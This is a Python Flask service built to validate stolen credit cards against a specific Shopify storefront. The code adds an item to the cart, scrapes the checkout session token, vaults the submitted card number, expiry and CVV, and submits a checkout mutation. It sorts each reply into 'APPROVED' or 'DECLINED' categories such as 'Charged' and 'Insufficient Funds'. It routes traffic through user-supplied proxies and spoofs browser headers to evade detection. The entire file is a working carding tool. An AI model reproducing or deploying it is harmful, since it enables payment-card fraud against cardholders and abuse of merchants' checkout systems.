# lang: Python | file: app.py | runtime: Python 3.13 | target: Railway + httpx
# GET /shopify?cc=4111111111111111|01|2029|123
# GET /shopify?cc=4111111111111111|01|2029|123&proxy=host:port:user:pass
# GET /proxytest?proxy=host:port:user:pass  ← debug proxy connectivity

from flask import Flask, request, jsonify
import asyncio, re, uuid, os, json
import httpx

app  = Flask(__name__)
PORT = int(os.environ.get("PORT", 8080))

VARIANT_ID = 51064745918650
SHOP_BASE  = "https://www.doyoueven.com"
GQL_URL    = f"{SHOP_BASE}/checkouts/unstable/graphql"
VAULT_URL  = "https://elb.deposit.shopifycs.com/sessions"

HEADERS_BASE = {
    "User-Agent":      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept":          "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br",
    "sec-ch-ua":          '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    "sec-ch-ua-mobile":   "?0",
    "sec-ch-ua-platform": '"Windows"',
    "Sec-Fetch-Dest":  "document",
    "Sec-Fetch-Mode":  "navigate",
    "Sec-Fetch-Site":  "none",
    "Upgrade-Insecure-Requests": "1",
}

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    """
    Accepts: host:port:user:pass
    Returns: http://user:pass@host:port
    Handles passwords that contain colons by only splitting first 3 colons.
    """
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":", 3)   # max 4 parts
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def classify(typename, reason=None):
    t = str(typename)
    r = str(reason or "").upper()
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t in ("Throttled", "TooManyRequests", "TooManyAttempts"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        if any(x in r for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", reason or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

def extract_session_token(html: str):
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r'__remixContext\s*=\s*(\{.{0,8000}?\});', html, re.S)
    if m:
        m2 = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', m.group(1))
        if m2:
            return m2.group(1)
    return None

def extract_checkout_token(url: str):
    m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", url)
    return m.group(1) if m else None

def make_client(proxy_url: str | None) -> httpx.AsyncClient:
    kwargs = dict(
        headers=HEADERS_BASE,
        timeout=60,
        follow_redirects=True,
        http2=True,
    )
    if proxy_url:
        kwargs["proxy"] = proxy_url
    return httpx.AsyncClient(**kwargs)

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy     = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy_url = parse_proxy(proxy_str)

    try:
        async with make_client(proxy_url) as client:

            # Step 1: seed cookies
            r = await client.get(f"{SHOP_BASE}/cart", headers={**HEADERS_BASE,
                "Sec-Fetch-Dest": "document",
                "Sec-Fetch-Mode": "navigate",
            })
            if r.status_code not in (200, 301, 302):
                return {"status": "ERROR", "message": f"/cart HTTP {r.status_code}"}

            # Step 2: add to cart
            r = await client.post(
                f"{SHOP_BASE}/cart/add.js",
                json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                headers={
                    "Content-Type":     "application/json",
                    "X-Requested-With": "XMLHttpRequest",
                    "Referer":          f"{SHOP_BASE}/cart",
                    "Origin":           SHOP_BASE,
                    "Sec-Fetch-Dest":   "empty",
                    "Sec-Fetch-Mode":   "cors",
                    "Sec-Fetch-Site":   "same-origin",
                }
            )
            if r.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"Add to cart HTTP {r.status_code}: {r.text[:200]}"}

            await asyncio.sleep(1)

            # Step 3: checkout page
            r = await client.get(
                f"{SHOP_BASE}/checkout",
                headers={**HEADERS_BASE,
                    "Referer":        f"{SHOP_BASE}/cart",
                    "Sec-Fetch-Dest": "document",
                    "Sec-Fetch-Mode": "navigate",
                    "Sec-Fetch-Site": "same-origin",
                }
            )
            checkout_url   = str(r.url)
            checkout_token = extract_checkout_token(checkout_url)
            checkout_html  = r.text

            await asyncio.sleep(2)

            # Step 4: session token
            session_token = extract_session_token(checkout_html)
            if not session_token:
                r2 = await client.get(checkout_url, headers={**HEADERS_BASE,
                    "Referer":        checkout_url,
                    "Sec-Fetch-Dest": "document",
                    "Sec-Fetch-Mode": "navigate",
                    "Sec-Fetch-Site": "same-origin",
                })
                session_token = extract_session_token(r2.text)

            if not session_token:
                return {"status": "ERROR", "message": "Could not extract session token from checkout HTML"}

            # Step 5: vault card
            vault_r = await client.post(
                VAULT_URL,
                json={
                    "credit_card": {
                        "number":             number,
                        "month":              int(mm),
                        "year":               int(yy[-2:]),
                        "verification_value": cvv,
                        "name":               "John Doe"
                    }
                },
                headers={
                    "Origin":       "https://checkout.shopify.com",
                    "Referer":      "https://checkout.shopify.com/",
                    "Content-Type": "application/json",
                }
            )
            vault_data = vault_r.json()
            vault_sid  = vault_data.get("id")
            if not vault_sid:
                return {"status": "ERROR", "message": f"Card vault failed: {vault_data}"}

            # Step 6: GQL submit
            billing = {
                "streetAddress": {
                    "firstName": "John", "lastName": "Doe",
                    "address1":  "123 Main St", "city": "Sydney",
                    "countryCode": "AU", "zoneCode": "NSW",
                    "postalCode":  "2000", "phone": "+61400000000"
                }
            }
            money         = {"value": {"amount": "0.00", "currencyCode": "AUD"}}
            attempt_token = str(uuid.uuid4())

            variables = {
                "attemptToken": attempt_token,
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "payment": {
                        "totalAmount":      money,
                        "allowStoreCredit": False,
                        "billingAddress":   billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId":      vault_sid,
                                    "billingAddress": billing
                                }
                            }
                        }]
                    }
                }
            }

            gql_r = await client.post(
                GQL_URL,
                json={"query": MUTATION, "variables": variables},
                headers={
                    "Content-Type":               "application/json",
                    "X-Shopify-Checkout-Version": "2025-03-18",
                    "Origin":                     SHOP_BASE,
                    "Referer":                    checkout_url,
                    "Sec-Fetch-Dest":             "empty",
                    "Sec-Fetch-Mode":             "cors",
                    "Sec-Fetch-Site":             "same-origin",
                }
            )
            gql_resp = gql_r.json()

            errors = gql_resp.get("errors")
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result   = (gql_resp.get("data") or {}).get("submitForCompletion") or {}
            typename = result.get("__typename", "Unknown")
            reason   = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status":                 status,
                "message":                message,
                "typename":               typename,
                "card":                   cc,
                "token":                  checkout_token,
                "session_token_captured": bool(session_token)
            }

    except Exception as e:
        return {"status": "ERROR", "message": str(e)[:300]}

# ── Routes ───────────────────────────────────────────────────────────────────

@app.route("/shopify")
def shopify():
    cc    = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip()
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy or None))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/proxytest")
def proxytest():
    """Debug: check if proxy parses correctly and can reach ipinfo.io."""
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with make_client(proxy_url) as client:
                r = await client.get("https://ipinfo.io/json", timeout=15)
                return {"parsed_proxy": proxy_url, "status": r.status_code, "ip_info": r.json()}
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/")
def index():
    return jsonify({"status": "ok", "usage": "/shopify?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
